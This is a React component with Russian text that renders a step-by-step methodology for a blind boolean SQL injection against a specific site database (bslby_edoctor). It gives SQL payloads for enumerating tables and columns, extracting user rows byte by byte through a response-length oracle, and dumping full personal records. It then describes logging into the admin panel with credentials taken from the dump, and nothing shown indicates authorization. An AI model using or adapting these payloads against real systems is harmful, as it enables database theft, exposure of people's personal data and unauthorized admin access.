const STEPS = [
  {
    phase: 'A',
    title: 'Перечисление таблиц',
    detail:
      'Список таблиц читается из information_schema.tables через GROUP_CONCAT(table_name) и вытягивается побайтно. Получено 58 таблиц базы bslby_edoctor.',
    sql: "SELECT GROUP_CONCAT(table_name SEPARATOR ',') FROM information_schema.tables WHERE table_schema=database()",
  },
  {
    phase: 'B',
    title: 'Схема: колонки, типы, счётчики',
    detail:
      'Сначала 12 разнородных таблиц разбираются целиком — из них собирается словарь имён колонок. Остальные читаются кодировкой «индекс в словаре» через FIELD(): на колонку уходит ~2 байта вместо ~15. Таблицы с неизвестной колонкой уходят в полное извлечение. Типы кодируются тем же способом против фиксированного списка типов MySQL, точные COUNT(*) — бинарным поиском.',
    sql: "SELECT GROUP_CONCAT(FIELD(column_name,'id','login',…) ORDER BY ordinal_position SEPARATOR ',') FROM information_schema.columns WHERE table_schema=database() AND table_name='ks_news'",
  },
  {
    phase: 'C',
    title: 'Выборка строк',
    detail:
      'Значения колонок читаются по одной через SELECT `col` FROM `tbl` LIMIT 1 OFFSET n. Двоичные и геометрические типы пропускаются, длина значения ограничивается 100 байтами. Выбрано по 3 строки из 23 таблиц с данными — 381 ячейка.',
    sql: 'SELECT `login` FROM `ks_be_users` LIMIT 1 OFFSET 0',
  },
  {
    phase: 'D',
    title: 'Полные строки по людям',
    detail:
      'Выборки не хватает для отчёта, поэтому строки вытягиваются целиком. Строки пакуются на стороне сервера в одну строку через GROUP_CONCAT с разделителями 0x1f/0x1e, и она читается побайтно — так стоимость окна равна стоимости одной строки, а не её ячеек. Сервер режет GROUP_CONCAT на group_concat_max_len (1024 B), поэтому окно подбирается по размеру строки и проверяется на обрезку отдельным запросом LENGTH(...). NULL заменяется на 0x1d: CONCAT_WS пропускает NULL и сдвинул бы все последующие колонки. Окна идут параллельно, вытяжка возобновляемая.',
    sql: "SELECT CONCAT(GROUP_CONCAT(CONCAT_WS(0x1f,IFNULL(`id`,CONCAT(0x1d)),…) ORDER BY `id` SEPARATOR 0x1e),0x1e) FROM (SELECT … FROM `ks_fe_users` ORDER BY `id` LIMIT 6 OFFSET 0) x",
  },
]

const ORACLE = [
  ['Истинное условие', '798 B', 'HTML новости'],
  ['Ложное условие', '9 B', '<h5></h5>'],
]

export function MethodPanel() {
  return (
    <div className="max-w-4xl space-y-5">
      <section className="border-t border-border pt-4">
        <h3 className="mb-2 font-mono text-[10px] tracking-[0.18em] text-muted-foreground uppercase">
          Шаг E: проверка доступа в админку
        </h3>
        <p className="text-[13px] leading-relaxed text-muted-foreground">
          Логин и пароль администратора берутся из дампа ks_be_users и подставляются в штатную
          форму входа — подбора нет. Съём панели ({'tools/edoctor/admin_panel.py'}) выполняется
          только GET-запросами плюс один POST на форму входа: разделы, эндпоинты списков,
          форма смены пароля и поведение числовых параметров пагинации. Обработчики блокировки,
          разблокировки и удаления найдены в клиентском JS и намеренно не вызывались.
        </p>
      </section>

      <section>
        <h3 className="mb-2 font-mono text-[10px] tracking-[0.18em] text-muted-foreground uppercase">
          Как читается байт
        </h3>
        <p className="text-[13px] leading-relaxed text-muted-foreground">
          Ответ приложения различается только длиной, поэтому каждый байт добывается
          бинарным поиском по ASCII-коду: 8 запросов на байт. Позиция определяется
          терминатором — <code className="font-mono text-foreground">ASCII(SUBSTRING(x,pos,1))</code>{' '}
          даёт 0 за концом строки, поэтому длина заранее не нужна.
        </p>
        <div className="mt-3 overflow-hidden rounded-md border border-border">
          <table className="w-full border-collapse font-mono text-[12px]">
            <thead>
              <tr className="bg-secondary/70 text-left text-[10px] tracking-[0.14em] text-muted-foreground uppercase">
                <th scope="col" className="px-3 py-2 font-normal">
                  Условие
                </th>
                <th scope="col" className="w-24 px-3 py-2 font-normal">
                  Тело
                </th>
                <th scope="col" className="px-3 py-2 font-normal">
                  Содержимое
                </th>
              </tr>
            </thead>
            <tbody>
              {ORACLE.map(([cond, size, body]) => (
                <tr key={cond} className="border-t border-border/70">
                  <td className="px-3 py-1.5 text-foreground">{cond}</td>
                  <td className="px-3 py-1.5 text-ok">{size}</td>
                  <td className="px-3 py-1.5 text-muted-foreground">{body}</td>
                </tr>
              ))}
            </tbody>
          </table>
        </div>
        <p className="mt-3 text-[13px] leading-relaxed text-muted-foreground">
          Пропускная способность ограничена сервером, а не сетью: статика отдаётся
          на 44 req/s при 40 соединениях, а тот же обработчик на PHP упирается в{' '}
          <span className="font-mono text-foreground">≈25 req/s</span> — дальше растёт
          только задержка. Ошибки MySQL приложение глушит в generic 9 B, значение в
          ответе не отражается, поэтому оракул честно даёт один бит на запрос.
        </p>
      </section>

      {STEPS.map((step) => (
        <section key={step.phase} className="border-t border-border pt-4">
          <div className="mb-2 flex items-baseline gap-3">
            <span className="rounded-sm bg-accent px-1.5 py-0.5 font-mono text-[11px] text-ok">
              {step.phase}
            </span>
            <h3 className="font-mono text-[13px] text-foreground">{step.title}</h3>
          </div>
          <p className="text-[13px] leading-relaxed text-muted-foreground">{step.detail}</p>
          <pre className="mt-2 overflow-x-auto rounded-md border border-border bg-secondary/50 p-3 font-mono text-[11px] leading-relaxed whitespace-pre-wrap text-ok/85">
            {step.sql}
          </pre>
        </section>
      ))}
    </div>
  )
}
